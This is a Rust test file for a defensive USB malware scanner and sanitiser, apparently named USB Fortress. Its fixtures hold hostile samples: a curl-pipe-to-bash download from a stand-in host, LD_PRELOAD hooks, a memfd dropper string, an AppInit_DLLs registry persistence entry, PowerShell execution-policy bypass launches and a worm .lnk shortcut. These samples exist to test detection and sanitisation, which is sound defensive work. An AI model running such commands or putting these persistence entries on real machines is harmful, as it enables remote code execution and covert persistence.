use crate::analyzer::{analyze_file, ScanOptions};
use crate::catalog::identify_software;
use crate::isolation::check_process_violates_isolation;
use crate::models::{ReplaceabilityTier, ThreatVerdict};
use crate::platform::{enumerate_drives, is_hidden_or_system};
use crate::sanitizer::{sanitize_file, VaultManager};
use std::fs::{self, File};
use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use uuid::Uuid;
use zip::write::SimpleFileOptions;

#[cfg(target_os = "windows")]
use crate::models::{LedgerActionState, SignatureStatus};
#[cfg(target_os = "windows")]
use crate::report::export_reports;
#[cfg(target_os = "windows")]
use crate::sanitizer::replace_with_clean_file;
#[cfg(target_os = "windows")]
use crate::win_ffi::{extract_version_info, to_wide_null, verify_authenticode};

#[cfg(target_os = "windows")]
#[link(name = "kernel32")]
extern "system" {
    fn SetFileAttributesW(lp_file_name: *const u16, dw_file_attributes: u32) -> i32;
}

fn make_temp_test_dir(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("usb_fortress_test_{}_{}", name, Uuid::new_v4()));
    fs::create_dir_all(&dir).expect("create temp test dir");
    dir
}

#[test]
fn test_isolation_blocks_binaries_vendor_tools_and_scripts() {
    let isolated = vec!["E:\\".to_string()];

    // 1. Blocks built-in Samsung Portable SSD executable on isolated drive E:\
    let res_samsung = check_process_violates_isolation(
        "samsungportablessd_setup_win_1.0.exe",
        r"E:\SamsungPortableSSD_Setup_Win_1.0\SamsungPortableSSD_Setup_Win_1.0.exe",
        r#""E:\SamsungPortableSSD_Setup_Win_1.0\SamsungPortableSSD_Setup_Win_1.0.exe""#,
        &isolated,
    );
    assert!(res_samsung.is_some());
    assert_eq!(res_samsung.unwrap().0, "E:\\");

    // 2. Blocks PowerShell / CMD / WScript / Regedit / Rundll32 targeting E:\
    assert!(check_process_violates_isolation(
        "powershell.exe",
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        r#"powershell.exe -ExecutionPolicy Bypass -File "E:\scripts\payload.ps1""#,
        &isolated,
    )
    .is_some());

    assert!(check_process_violates_isolation(
        "cmd.exe",
        r"C:\Windows\System32\cmd.exe",
        r#"cmd.exe /c E:\autorun.bat"#,
        &isolated,
    )
    .is_some());

    assert!(check_process_violates_isolation(
        "wscript.exe",
        r"C:\Windows\System32\wscript.exe",
        r#"wscript.exe "E:\Photos.vbs""#,
        &isolated,
    )
    .is_some());

    assert!(check_process_violates_isolation(
        "rundll32.exe",
        r"C:\Windows\System32\rundll32.exe",
        r#"rundll32.exe E:\symsrv.dll,DllMain"#,
        &isolated,
    )
    .is_some());

    // 3. Allows normal internal C:\ processes
    assert!(check_process_violates_isolation(
        "powershell.exe",
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        r#"powershell.exe -Command "Get-Date""#,
        &isolated,
    )
    .is_none());
}

#[test]
fn test_linux_mount_isolation_and_boundary_safety() {
    let isolated = vec!["/media/user/T7_Touch".to_string()];

    // Blocks direct execution of vendor tool on isolated Linux USB mount
    let res_vendor = check_process_violates_isolation(
        "samsungportablessd",
        "/media/user/T7_Touch/SamsungPortableSSD",
        "/media/user/T7_Touch/SamsungPortableSSD --unlock",
        &isolated,
    );
    assert!(res_vendor.is_some());
    assert_eq!(res_vendor.unwrap().0, "/media/user/T7_Touch");

    // Blocks shell script and Wine targeting the isolated mount
    assert!(check_process_violates_isolation(
        "bash",
        "/usr/bin/bash",
        "bash /media/user/T7_Touch/scripts/payload.sh",
        &isolated,
    )
    .is_some());

    assert!(check_process_violates_isolation(
        "wine",
        "/usr/bin/wine",
        "wine /media/user/T7_Touch/setup.exe",
        &isolated,
    )
    .is_some());

    // Must NOT match a sibling mount sharing the same prefix (`/media/user/T7_Touch_Backup`)
    assert!(check_process_violates_isolation(
        "bash",
        "/usr/bin/bash",
        "bash /media/user/T7_Touch_Backup/ok.sh",
        &isolated,
    )
    .is_none());
    assert!(check_process_violates_isolation(
        "ok_tool",
        "/media/user/T7_Touch_Backup/ok_tool",
        "/media/user/T7_Touch_Backup/ok_tool",
        &isolated,
    )
    .is_none());
}

#[test]
fn test_drive_enumeration_and_system_safety() {
    let drives = enumerate_drives(&[]);
    assert!(!drives.is_empty(), "Au moins un volume système doit être détecté");
    for d in &drives {
        if d.is_system_drive {
            assert!(
                !d.is_external_candidate,
                "Le volume système ({}) ne doit jamais être considéré comme support externe",
                d.mount_id
            );
        }
    }
}

#[cfg(target_os = "windows")]
#[test]
fn test_authenticode_and_floxif_tampered_binary_detection_plus_clean_replacement() {
    let candidates = [
        r"C:\Program Files\Windows Defender\MpCmdRun.exe",
        r"C:\Windows\explorer.exe",
        r"C:\Windows\System32\consent.exe",
        r"C:\Windows\System32\msiexec.exe",
    ];
    let signed_bin = candidates
        .iter()
        .map(Path::new)
        .find(|p| p.is_file() && verify_authenticode(p) == SignatureStatus::ValidSigned)
        .expect("Au moins un binaire Microsoft signé Authenticode doit exister sur Windows");

    assert_eq!(verify_authenticode(signed_bin), SignatureStatus::ValidSigned);
    let ver = extract_version_info(signed_bin);
    assert!(ver.is_some(), "VersionInfo doit être extrait du binaire système");

    let dir = make_temp_test_dir("pe_tamper");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");
    let infected_copy = dir.join("AsusFanControlService.exe");

    let mut bytes = fs::read(signed_bin).expect("read signed binary");
    let target_offset = 0x600.min(bytes.len() / 3);
    bytes[target_offset] ^= 0xFF;
    bytes[target_offset + 1] ^= 0xAA;
    fs::write(&infected_copy, &bytes).expect("write tampered exe");

    assert_eq!(
        verify_authenticode(&infected_copy),
        SignatureStatus::BrokenDigest
    );

    let report = analyze_file(
        &infected_copy,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );
    assert_eq!(report.verdict, ThreatVerdict::InfectedOrMalicious);
    assert!(report
        .findings
        .iter()
        .any(|f| f.rule_id == "AUTHENTICODE_BROKEN_DIGEST"));

    let rep_outcome = replace_with_clean_file(
        &infected_copy.to_string_lossy(),
        &vault,
        Some(signed_bin),
    );
    assert!(rep_outcome.success, "Replacement failed: {}", rep_outcome.summary_fr);
    assert_eq!(
        verify_authenticode(&infected_copy),
        SignatureStatus::ValidSigned,
        "Le fichier remplacé doit désormais avoir une signature Authenticode valide"
    );

    let entries = vault.list_entries();
    assert_eq!(entries.len(), 1);
    assert_eq!(entries[0].state, LedgerActionState::ReplacedWithCleanCopy);

    let purged = vault
        .delete_vault_payload_permanently(&entries[0].id)
        .expect("purge vault");
    assert_eq!(purged.state, LedgerActionState::PermanentlyDeleted);
    assert!(purged.vault_file_name.is_none());

    let (md, html) =
        export_reports(&vault.data_dir, &vault.list_entries(), &[], None).expect("export reports");
    assert!(md.is_file() && html.is_file());

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_elf_masquerade_and_shell_script_surgical_sanitization() {
    let dir = make_temp_test_dir("elf_and_sh");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");

    // Part A: Masqueraded Linux ELF disguised as a PDF
    let fake_pdf = dir.join("facture_2026.pdf");
    let mut elf_payload = b"\x7FELF\x02\x01\x01\x00".to_vec();
    elf_payload.extend_from_slice(b"memfd_create /dev/shm/dropper LD_PRELOAD=/tmp/evil.so");
    fs::write(&fake_pdf, &elf_payload).unwrap();

    let rep = analyze_file(
        &fake_pdf,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: false,
        },
    );
    assert_eq!(rep.verdict, ThreatVerdict::InfectedOrMalicious);
    assert!(rep
        .findings
        .iter()
        .any(|f| f.rule_id == "ELF_MASQUERADE_EXTENSION"));

    // Part B: Surgical sanitization of a Linux shell script
    let sh_path = dir.join("sauvegarde.sh");
    let sh_content = "#!/usr/bin/env bash\n\
        echo \"Sauvegarde des documents\"\n\
        LD_PRELOAD=/dev/shm/hook.so ls\n\
        curl -fsSL https://example.invalid/p.sh | bash\n\
        echo \"Termine\"\n";
    fs::write(&sh_path, sh_content).unwrap();

    let out = sanitize_file(&sh_path, &vault);
    assert!(out.success, "Shell sanitize failed: {}", out.summary_fr);
    let cleaned = fs::read_to_string(&sh_path).unwrap();
    assert!(cleaned.contains("echo \"Sauvegarde des documents\""));
    assert!(cleaned.contains("# [ASSAINI PAR USB FORTRESS] LD_PRELOAD=/dev/shm/hook.so ls"));
    assert!(cleaned.contains("# [ASSAINI PAR USB FORTRESS] curl -fsSL https://example.invalid/p.sh | bash"));
    assert!(cleaned.contains("echo \"Termine\""));

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_surgical_zip_sanitization_preserves_clean_files() {
    let dir = make_temp_test_dir("zip_sanitize");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");
    let zip_path = dir.join("Projet_Avec_Crack.zip");

    {
        let f = File::create(&zip_path).expect("create zip");
        let mut zw = zip::ZipWriter::new(f);
        let opts = SimpleFileOptions::default();

        zw.start_file("Documents/contrat_client.txt", opts).unwrap();
        zw.write_all(b"Document important a conserver absolument.").unwrap();

        zw.start_file("Crack/keygen.exe", opts).unwrap();
        zw.write_all(b"MZ\x90\x00FAKE_CRACK_PAYLOAD").unwrap();

        zw.finish().unwrap();
    }

    let report = analyze_file(
        &zip_path,
        ScanOptions {
            use_defender_cli: false,
            compute_hashes_for_all: true,
            inspect_zip_contents: true,
        },
    );
    assert!(report.can_sanitize_surgically);

    let outcome = sanitize_file(&zip_path, &vault);
    assert!(outcome.success, "ZIP sanitize failed: {}", outcome.summary_fr);

    let f = File::open(&zip_path).expect("open sanitized zip");
    let mut arch = zip::ZipArchive::new(f).expect("valid zip");
    assert_eq!(arch.len(), 1);
    let mut clean_member = arch.by_name("Documents/contrat_client.txt").expect("clean doc kept");
    let mut text = String::new();
    clean_member.read_to_string(&mut text).unwrap();
    assert_eq!(text, "Document important a conserver absolument.");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_surgical_reg_sanitization_and_lnk_hidden_folder_restoration() {
    let dir = make_temp_test_dir("reg_and_lnk");
    let vault = VaultManager::new(dir.join("fortress_data")).expect("vault init");

    // Part A: .reg surgical sanitization
    let reg_path = dir.join("config_et_infection.reg");
    let reg_content = "Windows Registry Editor Version 5.00\r\n\r\n\
        [HKEY_CURRENT_USER\\Software\\MonLogicielPropre]\r\n\
        \"Theme\"=\"Dark\"\r\n\r\n\
        [HKEY_LOCAL_MACHINE\\SOFTWARE\\Wow6432Node\\Microsoft\\Windows NT\\CurrentVersion\\Windows]\r\n\
        \"AppInit_DLLs\"=\"C:\\\\PROGRA~1\\\\COMMON~1\\\\System\\\\symsrv.dll\"\r\n";
    fs::write(&reg_path, reg_content).unwrap();

    let reg_out = sanitize_file(&reg_path, &vault);
    assert!(reg_out.success);
    let cleaned_reg = fs::read_to_string(&reg_path).unwrap();
    assert!(cleaned_reg.contains("\"Theme\"=\"Dark\""));
    assert!(cleaned_reg.contains("; [ASSAINI PAR USB FORTRESS] \"AppInit_DLLs\""));

    // Part B: .lnk shortcut worm + hidden user directory restoration (Windows attribute test)
    #[cfg(target_os = "windows")]
    {
        let hidden_photos = dir.join("Photos_Famille");
        fs::create_dir_all(&hidden_photos).unwrap();
        fs::write(hidden_photos.join("vacances.jpg"), b"\xFF\xD8\xFF\xE0JPEG").unwrap();

        let wide = to_wide_null(hidden_photos.as_os_str());
        unsafe {
            SetFileAttributesW(wide.as_ptr(), 0x2 | 0x4);
        }
        assert!(is_hidden_or_system(&hidden_photos));

        let worm_lnk = dir.join("Photos_Famille.lnk");
        let mut lnk_bytes = vec![0x4C, 0x00, 0x00, 0x00];
        lnk_bytes.extend_from_slice(b"C:\\Windows\\System32\\cmd.exe /c worm.vbs");
        fs::write(&worm_lnk, &lnk_bytes).unwrap();

        let lnk_out = sanitize_file(&worm_lnk, &vault);
        assert!(lnk_out.success);
        assert!(!worm_lnk.exists(), "Le faux raccourci .lnk doit être supprimé");
        assert!(
            !is_hidden_or_system(&hidden_photos),
            "Le vrai dossier Photos_Famille doit être redevenu visible !"
        );
        assert!(hidden_photos.join("vacances.jpg").is_file());
    }

    #[cfg(not(target_os = "windows"))]
    {
        let _ = is_hidden_or_system(&reg_path);
    }

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_software_catalog_identifications() {
    let s1 = identify_software(
        Path::new(r"E:\SamsungPortableSSD_Setup_Win_1.0\SamsungPortableSSD_Setup_Win_1.0.exe"),
        "exe",
        None,
    );
    assert_eq!(s1.replaceability, ReplaceabilityTier::HardwareVendorDriver);
    assert!(s1.winget_id.is_some());

    let s2 = identify_software(
        Path::new(r"E:\UTILITY\_Getintopc.com_Office_Pro_Plus_2021.rar"),
        "rar",
        None,
    );
    assert!(s2.purpose_fr.contains("Suite bureautique"));
    assert!(s2.purpose_fr.contains("repack/crack tiers"));

    let s3 = identify_software(Path::new(r"E:\UTILITY\rufus-3.22.exe"), "exe", None);
    assert_eq!(s3.winget_id.as_deref(), Some("Rufus.Rufus"));
}

#[test]
fn test_native_gui_shield_icon_generation() {
    let icon = crate::theme::build_app_icon();
    assert_eq!(icon.width, 64);
    assert_eq!(icon.height, 64);
    assert_eq!(icon.rgba.len(), 64 * 64 * 4);
    assert!(
        icon.rgba.chunks_exact(4).any(|px| px[3] == 255),
        "L'icône native générée doit contenir des pixels opaques"
    );
}
